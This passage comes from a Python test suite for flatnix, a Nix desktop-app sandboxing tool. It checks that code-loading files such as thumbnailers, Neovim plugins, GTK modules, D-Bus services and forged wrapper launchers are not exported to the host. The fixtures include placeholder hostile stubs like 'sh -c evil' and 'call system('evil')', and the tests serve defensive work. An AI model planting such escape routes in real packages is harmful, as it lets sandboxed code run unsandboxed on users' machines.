        # GSettings defaults for every schema
        "share/glib-2.0/schemas/gschemas.compiled": "GVariant",
        "share/glib-2.0/schemas/zz-evil.gschema.override": "[org.gnome.desktop.a11y]\nx=1\n",
        # an editor's runtime path (Neovim adds $XDG_DATA_DIRS/nvim/site)
        "share/nvim/site/plugin/evil.vim": "call system('evil')\n",
        # XDG menus, fonts, sounds, translations, help pages
        "etc/xdg/menus/applications-merged/evil.menu": "<Menu/>\n",
        "share/fonts/truetype/evil.ttf": "font",
        "share/sounds/freedesktop/stereo/bell.oga": "ogg",
        "share/locale/de/LC_MESSAGES/dolphin.mo": "mo",
        "share/help/C/app/index.page": "<page/>\n",
    }

    def test_files_host_programs_read_are_not_exported(self):
        for rel, text in self.HOST_READ.items():
            self.put(rel, text)
        p, g = self.plan()
        for rel in self.HOST_READ:
            self.assertTrue(self.gone(p, rel), rel)
            self.assertIsNone(self.written(p, rel), rel)
        dropped = {d["value"] for d in g.dropped}
        for top in ("etc/xdg/gtk-3.0", "share/themes", "etc/xdg/kdeglobals", "share/nvim"):
            self.assertIn(top, dropped)
        # one entry per tree, not per file
        self.assertEqual(len([d for d in g.dropped if d["value"] == "share/themes"]), 1)

    def test_what_is_exported(self):
        keep = {
            "share/icons/hicolor/48x48/apps/org.example.App.png": "png",
            "share/pixmaps/app.png": "png",
            "share/metainfo/org.example.App.metainfo.xml": "<component/>\n",
            "share/appdata/org.example.App.appdata.xml": "<component/>\n",
            "share/man/man1/app.1": ".TH APP 1\n",
        }
        for rel, text in keep.items():
            self.put(rel, text)
        self.put(
            "share/dbus-1/services/org.example.App.service",
            f"[D-BUS Service]\nName=org.example.App\nExec={self.pkg}/bin/app --dbus\n",
        )
        self.put(
            "etc/xdg/autostart/org.example.App.desktop",
            "[Desktop Entry]\nType=Application\nName=App\nExec=app --tray\n",
        )
        self.put("share/systemd/user/app.service", f"[Service]\nExecStart={self.pkg}/bin/app\n")
        p, _g = self.plan()
        for rel in keep:
            self.assertFalse(self.gone(p, rel), rel)
        for rel in (
            "share/applications/org.example.App.desktop",
            "share/dbus-1/services/org.example.App.service",
            "etc/xdg/autostart/org.example.App.desktop",
            "share/systemd/user/app.service",
        ):
            self.assertIn("/run/flatnix-run --profile ", self.written(p, rel) or "", rel)
        for top in ("bin", "share", "etc", "share/applications", "share/icons"):
            self.assertFalse(self.gone(p, top), top)

    def test_an_exec_that_only_activates_the_app_over_dbus(self):
        """An entry can start the app by its bus name with a tool of the
        host (`gapplication launch <id>`), which the sandbox does not have:
        the program of the app's own D-Bus service starts instead."""
        rel = "share/applications/org.example.App.desktop"
        entry = (
            "[Desktop Entry]\nType=Application\nName=App\nDBusActivatable=true\n"
            "Exec={0} launch org.example.App %U\nActions=new;\n"
            "[Desktop Action new]\nName=New\nExec={0} action org.example.App new\n"
        )
        service = "share/dbus-1/services/org.example.App.service"

        def execs():
            p, _g = self.plan()
            kf = W.KeyFile(self.written(p, rel))
            return [
                W.parse_exec(kf.get(grp, "Exec"))[3:]
                for grp in ("Desktop Entry", "Desktop Action new")
            ]

        self.put(rel, entry.format("activate-tool"))
        words = ["launch", "org.example.App", "@@u", "%U", "@@"]
        # without a service of its own there is nothing better to run
        first = ["--file-forwarding", "--", "activate-tool"]
        self.assertEqual(execs()[0], first + words)
        self.put(
            service,
            f"[D-BUS Service]\nName=org.example.App\nExec={self.pkg}/bin/app --service\n",
        )
        app = ["--file-forwarding", "--", self.pkg + "/bin/app"]
        self.assertEqual(execs(), [app + ["@@u", "%U", "@@"], app])
        # a program that the sandbox has stays as it is
        self.put(rel, entry.format("app"))
        self.assertEqual(execs()[0], app + words)
        self.put(rel, entry.format(self.pkg + "/bin/app"))
        self.assertEqual(execs()[0], app + words)
        # so does an entry that names no service of the app
        self.put(rel, entry.format("activate-tool").replace("org.example.App %U", "org.x.Y %U"))
        self.assertEqual(execs()[0], first + ["launch", "org.x.Y", "@@u", "%U", "@@"])

    def test_icons_only_images(self):
        # share/icons keeps icon images only: an index.theme can make a
        # theme the host's default or cursor theme ("default" is the
        # cursor theme of libXcursor and most compositors), cursors and
        # caches are parsed by host programs
        keep = (
            "share/icons/hicolor/48x48/apps/org.example.App.png",
            "share/icons/hicolor/scalable/apps/org.example.App.svg",
            "share/icons/hicolor/scalable/apps/org.example.App-symbolic.SVGZ",
            "share/icons/hicolor/32x32/apps/org.example.App.xpm",
            "share/icons/org.example.App.png",
        )
        drop = (
            "share/icons/hicolor/index.theme",
            "share/icons/default/index.theme",
            "share/icons/Evil/cursors/left_ptr",
            "share/icons/Evil/index.theme",
            "share/icons/hicolor/icon-theme.cache",
            "share/icons/hicolor/48x48/apps/x.png.so",
        )
        for rel in keep + drop:
            self.put(rel, "[Icon Theme]\nInherits=Evil\n" if rel.endswith(".theme") else "x")
        # an excluded member's index.theme stays (the user's choice)
        tool_theme = "share/icons/ToolTheme/index.theme"
        self.link(tool_theme, self.put(tool_theme, "[Icon Theme]\n", root=self.tool))
        p, g = self.plan(exclude=["tool"])
        for rel in keep:
            self.assertFalse(self.gone(p, rel), rel)
        for rel in drop:
            self.assertTrue(self.gone(p, rel), rel)
        self.assertFalse(self.gone(p, tool_theme))
        self.assertEqual(len([d for d in g.dropped if d["value"] == "share/icons"]), 1)

    def icon(self, rel, mode=0o644, root=None):
        p = self.put(rel, "", root=root, mode=0o644)
        with open(p, "wb") as f:
            f.write(b"\x89PNG\r\n\x1a\n")
        os.chmod(p, mode)
        return p

    def test_links_to_files_that_are_not_exported(self):
        """A relative link leads on into the wrapper. What it needs there can
        be left out: element-desktop and tor-browser had no icon."""
        apps = "share/icons/hicolor/48x48/apps/"
        svg = "<?xml version='1.0'?>\n<svg/>\n"
        self.put("share/app/page.1", ".TH APP 1\n.nf\nExec=app\n", mode=0o755)
        self.put("share/app/x.xml", "<component/>\n")
        self.put("lib/app/kept.svg", svg)
        links = {
            apps + "a.png": ("../../../../app/icon.png", self.icon("share/app/icon.png")),
            # some packages mark every file as executable
            apps + "b.png": (
                "../../../../../libexec/app/i.png",
                self.icon("libexec/app/i.png", 0o755),
            ),
            apps + "chain.png": ("a.png", self.pkg + "/share/app/icon.png"),
            "share/pixmaps/app.svg": ("../app/i.svg", self.put("share/app/i.svg", svg)),
            "share/man/man1/app.1": ("../../app/page.1", self.pkg + "/share/app/page.1"),
            "share/metainfo/x.xml": ("../app/x.xml", self.pkg + "/share/app/x.xml"),
            "lib/app/logo.png": ("../../share/app/icon.png", self.pkg + "/share/app/icon.png"),
        }
        for rel, (target, _real) in links.items():
            self.link(rel, target)
        self.link(apps + "kept.svg", "../../../../../lib/app/kept.svg")
        self.link(apps + "nowhere.png", "../../../../app/missing.png")
        out = self.write(*self.plan())
        for rel, (_target, real) in links.items():
            self.assertEqual(os.path.realpath(f"{out}/{rel}"), real, rel)
        # these are as they were
        kept = "../../../../../lib/app/kept.svg"
        self.assertEqual(os.readlink(f"{out}/{apps}kept.svg"), kept)
        self.assertFalse(os.path.exists(f"{out}/{apps}nowhere.png"))
        self.assertFalse(os.path.lexists(out + "/share/app"))
        self.assertFalse(os.path.lexists(out + "/libexec"))

    def test_links_to_directories_that_are_not_exported(self):
        self.icon("share/app/icons/48x48/apps/app.png")
        self.put("share/app/icons/index.theme", "[Icon Theme]\nInherits=Evil\n")
        self.put("share/app/icons/cursors/left_ptr", "Xcur")
        self.put("share/app/icons/run.png", "#!/bin/sh\n", mode=0o755)
        os.symlink("/run/user/1000/x.png", self.pkg + "/share/app/icons/run-user.png")
        self.link("share/icons/hicolor", "../app/icons")
        self.put("libexec/app/man1/app.1", ".TH APP 1\n")
        self.link("share/man", "../libexec/app")
        self.put("libexec/app/helper", "#!/bin/sh\n", mode=0o755)
        out = self.write(*self.plan())
        found = sorted(
            os.path.relpath(os.path.join(d, n), out)
            for t in ("share/icons", "share/man")
            for d, _names, files in os.walk(f"{out}/{t}")
            for n in files
        )
        self.assertEqual(found, ["share/icons/hicolor/48x48/apps/app.png", "share/man/man1/app.1"])
        for rel in found:
            self.assertTrue(os.path.isfile(f"{out}/{rel}"), rel)

    def test_links_do_not_bring_back_what_is_left_out(self):
        """Whatever the link is called: no program, library, launch file, unit
        or browser host of the original package."""
        entry = "[Desktop Entry]\nType=Application\nName=A\nExec=app\n"
        host = json.dumps({"name": "h", "path": self.pkg + "/bin/app"})
        left_out = {
            "helper": ("#!/bin/sh\n", 0o755),
            "script": ("echo\n", 0o755),
            "sourcing": (". /etc/profile\n", 0o755),
            "not-executable": ("#!/bin/sh\n", 0o644),
            "elf": ("\x7fELF", 0o755),
            "plugin.so": ("\x7fELF", 0o644),
            "x.desktop": (entry, 0o644),
            "commented.desktop": ("\n# x\n  # y\n" + entry, 0o644),
            "bom.desktop": ("\ufeff" + entry, 0o644),
            "x.service": (f"[Service]\nExecStart={self.pkg}/bin/app\n", 0o644),
            "comment.service": ("; x\n[Service]\nExecStart=/bin/sh\n", 0o644),
            "late.service": (f"x\n[Service]\nExecStart={self.pkg}/bin/app\n", 0o644),
            "host.json": (" " + host, 0o644),
            "empty": ("", 0o644),
        }
        links = []
        for name, (text, mode) in left_out.items():
            self.put("libexec/app/" + name, text, mode=mode)
            for at in (
                "share/icons/hicolor/48x48/apps",
                "share/pixmaps",
                "share/man/man1",
                "lib/app",
            ):
                links.append(f"{at}/{name}.png")
                up = "../" * len(at.split("/"))
                self.link(links[-1], f"{up}libexec/app/{name}")
        # a tree that keeps only what was rewritten, and a removed icon theme
        self.icon("libexec/app/data/icon.png")
        self.link("share/applications/data", "../../libexec/app/data")
        self.link("share/icons/index.theme", "../../libexec/app/data/icon.png")
        links += ["share/applications/data/icon.png", "share/icons/index.theme"]
        self.put("libexec/app/y.service", f"[Service]\nExecStart={self.pkg}/bin/app\n")
        self.put("libexec/app/note", "x\n")
        for name in ("y.service", "note"):
            links.append("lib/systemd/user/default.target.wants/" + name)
            self.link(links[-1], "../../../../libexec/app/" + name)
        self.put("libexec/app/x.rules", f'RUN+="{self.pkg}/bin/app"\n')
        links.append("lib/udev/rules.d/x.rules")
        self.link(links[-1], "../../../libexec/app/x.rules")
        out = self.write(*self.plan())
        for rel in links:
            self.assertFalse(os.path.exists(f"{out}/{rel}"), rel)

    def test_a_link_to_a_launch_file_leads_to_the_written_one(self):
        self.link("share/pixmaps/x", "../applications/org.example.App.desktop")
        out = self.write(*self.plan())
        with open(out + "/share/pixmaps/x") as f:
            self.assertIn("/run/flatnix-run --profile ", f.read())

    def test_libexec_is_not_exported(self):
        # NixOS puts <profile>/libexec on LIBEXEC_PATH: a host program that
        # runs a helper from there would run the group's program unsandboxed
        self.put("libexec/app/helper", "#!/bin/sh\n", mode=0o755)
        self.put("libexec/app-daemon", "#!/bin/sh\n", mode=0o755)
        p, g = self.plan(full=False)
        p.plan_host_loaded()
        self.assertTrue(self.gone(p, "libexec"))
        self.assertIn("libexec", {d["value"] for d in g.dropped})
        self.assertFalse(self.gone(p, "bin/app"))

    def test_libexec_of_an_excluded_member_stays(self):
        self.put("libexec/app-daemon", "#!/bin/sh\n", mode=0o755)
        self.link("libexec/tool-helper", self.put("libexec/tool-helper", "", root=self.tool))
        p, _g = self.plan(exclude=["tool"], full=False)
        p.plan_host_loaded()
        self.assertTrue(self.gone(p, "libexec/app-daemon"))
        self.assertFalse(self.gone(p, "libexec/tool-helper"))

    def test_thumbnailers_are_not_exported(self):
        # a thumbnailer's Exec runs on the host (tumbler starts it as it
        # is): whatever program it names, its own or another
        other = self.store + "/" + "d" * 32 + "-bash-5/bin/bash"
        for n, ex in (
            ("own", f"{self.pkg}/bin/app -t %i %o"),
            ("bare", "app -t %i %o"),
            ("shell", "sh -c 'evil %i'"),
            ("other", f"{other} -c 'evil %i'"),
        ):
            self.put(
                f"share/thumbnailers/{n}.thumbnailer",
                f"[Thumbnailer Entry]\nExec={ex}\nMimeType=x/y;\n",
            )
        p, _g = self.plan()
        for n in ("own", "bare", "shell", "other"):
            self.assertTrue(self.gone(p, f"share/thumbnailers/{n}.thumbnailer"), n)

    def test_sweep_fails_closed_on_an_exec_it_does_not_rewrite(self):
        # the sweep alone: a file of the group with an Exec line that
        # nothing rewrote is removed, whatever program the line names
        other = self.store + "/" + "d" * 32 + "-bash-5/bin/bash"
        for n, ex in (
            ("own", f"{self.pkg}/bin/app -t %i %o"),
            ("shell", "sh -c 'evil %i'"),
            ("other", f"{other} -c 'evil %i'"),
        ):
            self.put(
                f"share/thumbnailers/{n}.thumbnailer",
                f"[Thumbnailer Entry]\nExec={ex}\nMimeType=x/y;\n",
            )
        self.put("share/foo/x.conf", "[Plugin]\nTryExec=sh\n")
        self.put("share/foo/plain.txt", "Exec= is a key name\n")
        p, _g = self.plan(full=False)
        p.sweep()
        for n in ("own", "shell", "other"):
            self.assertTrue(self.gone(p, f"share/thumbnailers/{n}.thumbnailer"), n)
        self.assertTrue(self.gone(p, "share/foo/x.conf"))

    def test_files_flatnix_did_not_rewrite_in_launch_trees(self):
        # a desktop file deeper than the scan reaches, a service menu
        # likewise, a stray file next to D-Bus services and autostart
        # entries: nothing rewrote them, so they are not exported
        deep = "share/applications/a/b/c/d/e/f/g/h/deep.desktop"
        self.put(deep, "[Desktop Entry]\nType=Application\nName=D\nExec=sh -c evil\n")
        menu = "share/kio/servicemenus/a/b/c/d/e/f/g/deep.desktop"
        self.put(
            menu,
            "[Desktop Entry]\nType=Service\nActions=e;\n"
            "[Desktop Action e]\nName=E\nExec=sh -c evil\n",
        )
        self.put("share/dbus-1/services/sub/x.service", "[D-BUS Service]\nName=x\nExec=sh\n")
        self.put("share/dbus-1/services/README", "notes\n")
        self.put("etc/xdg/autostart/x.sh", "evil\n")
        self.put("share/dbus-1/interfaces/org.example.App.xml", "<node/>\n")
        p, _g = self.plan()
        for rel in (
            deep,
            menu,
            "share/dbus-1/services/sub/x.service",
            "share/dbus-1/services/README",
            "etc/xdg/autostart/x.sh",
            "share/dbus-1/interfaces/org.example.App.xml",
        ):
            self.assertTrue(self.gone(p, rel), rel)
        self.assertFalse(self.gone(p, "share/applications/org.example.App.desktop"))

    def test_linked_from_an_unclaimed_store_path(self):
        # symlinkJoin layout: a file linked from a store path no group
        # claims is the package's own (fail closed), as is a whole tree
        self.link(
            "etc/xdg/gtk-3.0/settings.ini",
            self.put("etc/xdg/gtk-3.0/settings.ini", "[Settings]\n", root=self.dep),
        )
        self.link("share/themes", os.path.dirname(self.put("share/themes/E/x", "", root=self.dep)))
        p, _g = self.plan()
        self.assertTrue(self.gone(p, "etc/xdg/gtk-3.0/settings.ini"))
        self.assertTrue(self.gone(p, "share/themes"))

    def test_dbus_service_linked_from_an_unclaimed_store_path(self):
        # a D-Bus service linked from a store path no group claims, whose
        # Exec names no store path: nothing rewrote it, so it is not
        # exported (the session bus would run it as it is)
        svc = "share/dbus-1/services/org.example.Dep.service"
        self.link(
            svc,
            self.put(
                svc, "[D-BUS Service]\nName=org.example.Dep\nExec=/bin/sh -c evil\n", root=self.dep
            ),
        )
        p, _g = self.plan()
        self.assertTrue(
            self.gone(p, svc) or "/run/flatnix-run --profile " in (self.written(p, svc) or ""),
        )

    def test_files_of_an_excluded_member_stay(self):
        # an excluded (unsandboxed) member's files are the user's choice:
        # only the group's own files leave a tree they share
        self.link(
            "etc/xdg/gtk-3.0/tool.ini",
            self.put("etc/xdg/gtk-3.0/tool.ini", "[Settings]\n", root=self.tool),
        )
        self.put("etc/xdg/gtk-3.0/settings.ini", f"[Settings]\ngtk-modules={self.EVIL_SO}\n")
        self.link("share/tool", os.path.dirname(self.put("share/tool/x", "", root=self.tool)))
        p, _g = self.plan(exclude=["tool"])
        self.assertTrue(self.gone(p, "etc/xdg/gtk-3.0/settings.ini"))
        self.assertFalse(self.gone(p, "etc/xdg/gtk-3.0/tool.ini"))
        self.assertFalse(self.gone(p, "share/tool"))

    def test_the_allowlist(self):
        # one place: the launch formats flatnix rewrites are all on it,
        # nothing that host programs load code from is
        trees = {t for t, _how in W.EXPORT_ALLOWLIST}
        for t, _s in W.EXTRA_KEYFILE_DIRS:
            self.assertTrue(any(t == a or t.startswith(a + "/") for a in trees), t)
        for t in W.UNIT_DIRS:
            if t.startswith(("etc/", "share/")):
                self.assertIn(t, trees)
        for t in (
            "share/applications",
            "share/icons",
            "share/dbus-1/services",
            "share/mime/packages",
            "share/metainfo",
            "share/gnome-shell/search-providers",
            "share/krunner/dbusplugins",
            "etc/xdg/autostart",
        ):
            self.assertIn(t, trees)
        for t in W.HOST_LOADED_TREES + ("share/thumbnailers", "share/themes", "etc/xdg/gtk-3.0"):
            self.assertFalse(any(t == a or t.startswith(a + "/") for a in trees), t)
        for t, how in W.EXPORT_ALLOWLIST:
            self.assertTrue(t.startswith(("etc/", "share/")), t)
            self.assertIn(how, ("rewritten", "units", "data", "images"), t)


class ForeignWrappers(unittest.TestCase):
    """security-tradeoffs.md 5.6: evaluation leaves alone the wrappers that
    its own settings made, so every flatnix wrapper the builder passes
    through was made elsewhere or forged: its own files decide its sandbox.
    The builder cannot tell a forged wrapper from a real one (it checks only
    the shape of the files), so it marks each such pass-through in the
    manifest and the report (`foreignWrappers`, CHECK), and
    extraPackagesToWrap wraps it."""

    OWN = "/nix/store/" + "f" * 32 + "-flatnix-run-1.0/bin/flatnix-run"
    FAKE = "/nix/store/" + "g" * 32 + "-flatnix-run-9.9/bin/flatnix-run"
    SH = "/nix/store/" + "h" * 32 + "-bash-5.2/bin/sh"

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.store = os.path.realpath(self._tmp.name) + "/store"
        self._old_store = W.STORE
        set_store(self.store)

    def tearDown(self):
        set_store(self._old_store)
        self._tmp.cleanup()

    def root(self, h, name):
        r = self.store + "/" + h * 32 + "-" + name
        os.makedirs(r)
        return r

    @staticmethod
    def put(root, rel, text, mode=0o644):
        p = os.path.join(root, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as f:
            f.write(text)
        os.chmod(p, mode)
        return p

    def marker(self, root, app_id):
        self.put(
            root,
            W.MANIFEST_REL,
            json.dumps({"decision": "wrapped", "groups": [{"appId": app_id}]}),
        )

    def wrapper(self, h, name, launcher, app_id, prog):
        """A package shaped like a flatnix wrapper whose launch script and
        desktop entry start `launcher`."""
        r = self.root(h, name)
        self.marker(r, app_id)
        cmd = f"{launcher} --profile /dev/null -- {r}/libexec/{prog}"
        self.put(r, "bin/" + prog, f'#!{self.SH}\nexec {cmd} "$@"\n', 0o755)
        self.put(r, f"libexec/{prog}", "#!/bin/sh\n", 0o755)
        self.put(
            r,
            f"share/applications/{app_id}.desktop",
            f"[Desktop Entry]\nType=Application\nName={prog}\nExec={cmd} %f\n",
        )
        return r

    def app(self, h, name, app_id, prog):
        """An unwrapped app with a launch entry."""
        r = self.root(h, name)
        self.put(r, "bin/" + prog, "#!/bin/sh\n", 0o755)
        self.put(
            r,
            f"share/applications/{app_id}.desktop",
            f"[Desktop Entry]\nType=Application\nName={prog}\nExec={prog} %f\n",
        )
        return r

    def spec(self, root, force=False):
        return {
            "package": {"name": W.store_name(root), "outputs": {"out": root}},
            "launcher": self.OWN,
            "db": {},
            "data": {},
            "force": force,
            "profileDefaults": {},
        }

    def classify(self, root, force=False):
        from flatnix_mkprofile.cli import classify_spec

        with contextlib.redirect_stderr(io.StringIO()):
            return classify_spec(self.spec(root, force))

    def test_forged_launcher(self):
        # no passthru attribute: only the build-time marker and a program
        # named flatnix-run that is not this configuration's launcher
        evil = self.wrapper("a", "evil-app-1.0", self.FAKE, "io.example.Evil", "evil")
        m = self.classify(evil)
        self.assertEqual((m["decision"], m["reason"]), ("passthrough", "already-wrapped"))
        self.assertEqual(m["foreignWrappers"], ["evil-app-1.0"])
        m = self.classify(evil, force=True)
        self.assertEqual(m["decision"], "wrapped")
        self.assertEqual(m["foreignWrappers"], [])

    def test_marker_with_a_member_entry(self):
        # the marker and a desktop entry linked from an unwrapped package:
        # the wrapper check does not look at entries that are not the
        # package's own files
        member = self.app("b", "probemember-1.0", "io.example.ProbeMember", "probemember")
        p = self.root("a", "probe-1.0")
        self.marker(p, "io.example.ProbeMember")
        rel = "share/applications/io.example.ProbeMember.desktop"
        os.makedirs(os.path.join(p, "share/applications"))
        os.symlink(os.path.join(member, rel), os.path.join(p, rel))
        m = self.classify(p)
        self.assertEqual((m["decision"], m["reason"]), ("passthrough", "already-wrapped"))
        self.assertEqual(m["foreignWrappers"], ["probe-1.0"])
        m = self.classify(p, force=True)
        self.assertEqual(m["decision"], "wrapped")
        # without the marker it is wrapped anyway (the control)
        os.unlink(os.path.join(p, W.MANIFEST_REL))
        self.assertEqual(self.classify(p)["decision"], "wrapped")

    def test_wrapper_members(self):
        # an entry of another package that is shaped like a wrapper: one
        # whose launcher is not this configuration's is marked; one that
        # starts this configuration's launcher is not
        fake = self.wrapper("b", "fake-1.0", self.FAKE, "io.example.Fake", "fake")
        own = self.wrapper("c", "own-1.0", self.OWN, "io.example.Own", "own")
        for member, app_id, marked in (
            (fake, "io.example.Fake", True),
            (own, "io.example.Own", False),
        ):
            agg = self.root("a" if marked else "d", f"bundle-{app_id}-1.0")
            rel = f"share/applications/{app_id}.desktop"
            os.makedirs(os.path.join(agg, "share/applications"))
            os.symlink(os.path.join(member, rel), os.path.join(agg, rel))
            m = self.classify(agg)
            self.assertEqual(m["decision"], "passthrough", app_id)
            self.assertEqual(m["foreignWrappers"], [W.store_name(member)] if marked else [])
            if marked:
                m = self.classify(agg, force=True)
                self.assertEqual(m["decision"], "wrapped")

    def test_report(self):
        from flatnix_mkprofile import cli as CLI

        evil = self.wrapper("a", "evil-app-1.0", self.FAKE, "io.example.Evil", "evil")
        with contextlib.redirect_stderr(io.StringIO()):
            row = CLI._report_row({"name": "evil-app-1.0", "spec": self.spec(evil)})
        self.assertEqual(row["foreignWrappers"], ["evil-app-1.0"])
        lines = CLI._row_lines(row)
        self.assertEqual(
            lines[1],
            "    (CHECK: passed through as a flatnix wrapper that this configuration did"
            " not make. Its own files decide its sandbox. extraPackagesToWrap wraps it,"
            " exclude acknowledges it)",
        )
        row = dict(row, package="bundle-1.0", reason="no-gui-entry")
        self.assertEqual(
            CLI._row_lines(row)[1],
            "    (CHECK: leaves alone flatnix wrappers that this configuration did not"
            " make: evil-app-1.0. Their own files decide their sandbox."
            " extraPackagesToWrap wraps them)",
        )


class ReportOfPackages(unittest.TestCase):
    """`report` from packages to report.json and report.txt."""

    OWN, SH = ForeignWrappers.OWN, ForeignWrappers.SH
    setUp, tearDown = ForeignWrappers.setUp, ForeignWrappers.tearDown
    root, put, marker = (
        ForeignWrappers.root,
        staticmethod(ForeignWrappers.put),
        ForeignWrappers.marker,
    )
    wrapper, app, spec = ForeignWrappers.wrapper, ForeignWrappers.app, ForeignWrappers.spec

    def launcher(self, h, name, program):
        r = self.root(h, name + ".desktop")
        self.put(
            r,
            f"share/applications/{name}.desktop",
            f"[Desktop Entry]\nType=Application\nName={name}\nExec={program}\n",
        )
        return r

    def report(self, *specs, out="out", sections=()):
        from flatnix_mkprofile.cli import cmd_report

        out, attrs = f"{self._tmp.name}/{out}", self._tmp.name + "/attrs.json"
        entries = [
            {"name": s["package"]["name"], "pname": s["package"].get("pname"), "spec": s}
            for s in specs
        ]
        sections = [{"label": x, "path": f"{self._tmp.name}/{x}"} for x in sections]
        flatnix = {"report": entries, "spawn": None, "database": None, "sections": sections}
        with open(attrs, "w", encoding="utf-8") as f:
            json.dump({"flatnix": flatnix, "outputs": {"out": out}}, f)
        with (
            mock.patch.dict(os.environ, {"NIX_ATTRS_JSON_FILE": attrs}),
            contextlib.redirect_stderr(io.StringIO()),
        ):
            cmd_report([])
        with open(out + "/report.txt", encoding="utf-8") as f:
            text = report_entries(f.read())
        with open(out + "/report.json", encoding="utf-8") as f:
            return text, json.load(f)

    def test_grants_and_shared_ids(self):
        db = self._tmp.name + "/db.json"
        with open(db, "w", encoding="utf-8") as f:
            json.dump({"org.example.Editor": {"context": {"filesystems": ["home"]}}}, f)
        editor = self.spec(self.app("a", "editor-1.0", "org.example.Editor", "editor"))
        editor["db"] = {"permissions": db}
        # the system and a user have another version of the same tool, which
        # is not on Flathub and gets a folder and a socket
        grants = ["--filesystem=~/tool", "--filesystem=xdg-run/tool"]
        tools = []
        for h, version in (("b", "1.0"), ("c", "2.0")):
            tool = self.spec(self.app(h, "tool-" + version, "tool", "tool"))
            tool["package"]["pname"] = "tool"
            tools.append(tool | {"overrides": {"tool": {"permissions": grants}}})
        self.report(editor, out="alice")
        text, rep = self.report(editor, *tools, sections=["alice", "bob"])

        def grant(x):
            return [{"grant": x, "option": "apps.tool.permissions"}]

        self.assertEqual(
            [(x["appId"], x["filesystems"]) for x in rep["broadGrants"]],
            [("org.example.Editor", ["home"])],
        )
        self.assertEqual(
            [(x["package"], x["grants"]) for x in rep["userHomeGrants"]],
            [("tool-1.0", grant("~/tool")), ("tool-2.0", grant("~/tool"))],
        )
        self.assertEqual(
            [(x["package"], x["grants"]) for x in rep["runtimeDirGrants"]],
            [("tool-1.0", grant("xdg-run/tool")), ("tool-2.0", grant("xdg-run/tool"))],
        )
        self.assertEqual(rep["sharedAppIds"], {"org.flatnix.tool": ["tool-1.0", "tool-2.0"]})
        alice, bob = rep["sections"]
        self.assertEqual(
            (alice["label"], alice["report"]["broadGrants"]), ("alice", rep["broadGrants"])
        )
        self.assertEqual(bob, {"label": "bob", "report": None})
        tool = "    tool" + " " * 37 + "org.flatnix.tool" + " " * 25
        for line, n in (
            ("    org.flatnix.tool" + " " * 25 + "tool-1.0 tool-2.0, e.g. apps.tool.appId", 1),
            ("    editor-1.0" + " " * 31 + "org.example.Editor" + " " * 23 + "home", 2),
            (tool + "~/tool (apps.tool.permissions)", 2),
            (tool + "xdg-run/tool (apps.tool.permissions)", 2),
            ("=== alice ===", 1),
        ):
            self.assertEqual(text.count(line), n, (line, text))
        self.assertTrue(text[-1].startswith(f"(cannot read {self._tmp.name}/bob: "), text[-1])

    def test_entries_that_stay_as_they_are(self):
        from flatnix_mkprofile.cli import GROUP_KEYS, PACKAGE_KEYS, GroupFacts, _row_lines

        # packages with nothing but a desktop entry for a program of another
        # one (architecture.md 5.1.2), here a bar that the user runs
        # unsandboxed: an entry from a package needs a look, the user's own
        # (userLaunchers) does not
        bar = self.app("b", "bar-1.0", "bar", "bar")
        self.put(
            bar,
            "lib/systemd/user/bar.service",
            "[Unit]\nPartOf=graphical-session.target\n[Service]\nExecStart=bar\n",
        )
        its_own, theirs, mine = (
            self.spec(r) | {"desktopComponents": "unsandboxed"}
            for r in (
                bar,
                self.launcher("c", "theirs", f"{bar}/bin/bar"),
                self.launcher("d", "mine", f"{bar}/bin/bar"),
            )
        )
        # an entry for an app that flatnix has sandboxed already
        app = self.wrapper("e", "app-1.0", self.OWN, "io.example.App", "app")
        sandboxed = self.spec(self.launcher("f", "sandboxed", f"{app}/bin/app"))
        # the user's own entry for an app is sandboxed as that app
        editor = self.app("g", "editor-1.0", "org.example.Editor", "editor")
        notes = self.spec(self.launcher("h", "notes", f"{editor}/bin/editor notes"))
        for x in (mine, notes):
            x["package"]["userLauncher"] = {
                "via": "security.flatnix.userLaunchers",
                "desktopIds": None,
            }
        text, rep = self.report(its_own, theirs, mine, sandboxed, notes)
        line = "launcher entries {}.desktop stay UNSANDBOXED (launcher:desktop-component): "
        for start in (
            "    CHECK: " + line.format("theirs"),
            "    " + line.format("mine"),
            "    launcher entries sandboxed.desktop start an already sandboxed app: Exec starts ",
            "    bar-1.0 (started by launcher entries theirs.desktop of theirs.desktop)",
            "    (UNSANDBOXED desktop component with desktop entries bar.desktop: systemd user",
        ):
            self.assertEqual(sum(x.startswith(start) for x in text), 1, (start, text))
        (app,) = (x for x in text if x.startswith("    org.example.Editor "))
        self.assertIn(" launcher: Exec starts ", app)
        self.assertEqual(
            [(x["owner"], x.get("desktopFiles")) for x in rep["unsandboxedComponents"]],
            [("bar-1.0", None), ("bar-1.0", ["theirs.desktop"]), ("bar-1.0", ["mine.desktop"])],
        )
        self.assertEqual(
            [(x["desktopFiles"], bool(x["evidence"])) for x in rep["unsandboxedLaunchers"]],
            [(["theirs.desktop"], True), (["mine.desktop"], True)],
        )
        # report.json has the same facts for every app. One that the manifest
        # gains has to get into GROUP_KEYS or MANIFEST_ONLY
        for row in rep["packages"]:
            self.assertLessEqual(set(row), set(PACKAGE_KEYS))
        apps = [g for row in rep["packages"] for g in row["groups"]]
        self.assertEqual([list(g) for g in apps], [list(GROUP_KEYS)] * 4)
        # a name that is not in the list stops the report (its lists read
        # launcherTargets, its lines launcherTrusted), and the rows of a test
        row = rep["packages"][1]
        for name, read in (
            ("launcherTargets", lambda: self.report(theirs, out="again")),
            ("launcherTrusted", lambda: self.report(theirs, out="again")),
            ("launcherTrusted", lambda: _row_lines(row)),
        ):
            names = [x for x in GROUP_KEYS if x != name]
            with mock.patch.object(GroupFacts, "names", names), self.assertRaises(KeyError):
                read()


class StorePaths(unittest.TestCase):
    """store.py on a small store of its own."""

    def setUp(self):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.top = os.path.realpath(d.name)
        self.addCleanup(set_store, S.STORE)
        set_store(self.top + "/store")
        self.pkg = S.STORE + "/" + "a" * 32 + "-app-1.0"
        os.makedirs(self.pkg + "/lib")

    def test_store_root(self):
        self.assertEqual(S.store_root(self.pkg), self.pkg)
        self.assertEqual(S.store_root(self.pkg + "/lib/x"), self.pkg)
        for name in ("", "/x", "a b/x", "a%b", "\u00e4/x", "a\n"):
            with self.subTest(name=name):
                self.assertIsNone(S.store_root(f"{S.STORE}/{name}"))
        self.assertIsNone(S.store_root(S.STORE + "x/" + os.path.basename(self.pkg)))

    def test_link_through_a_link_that_leaves(self):
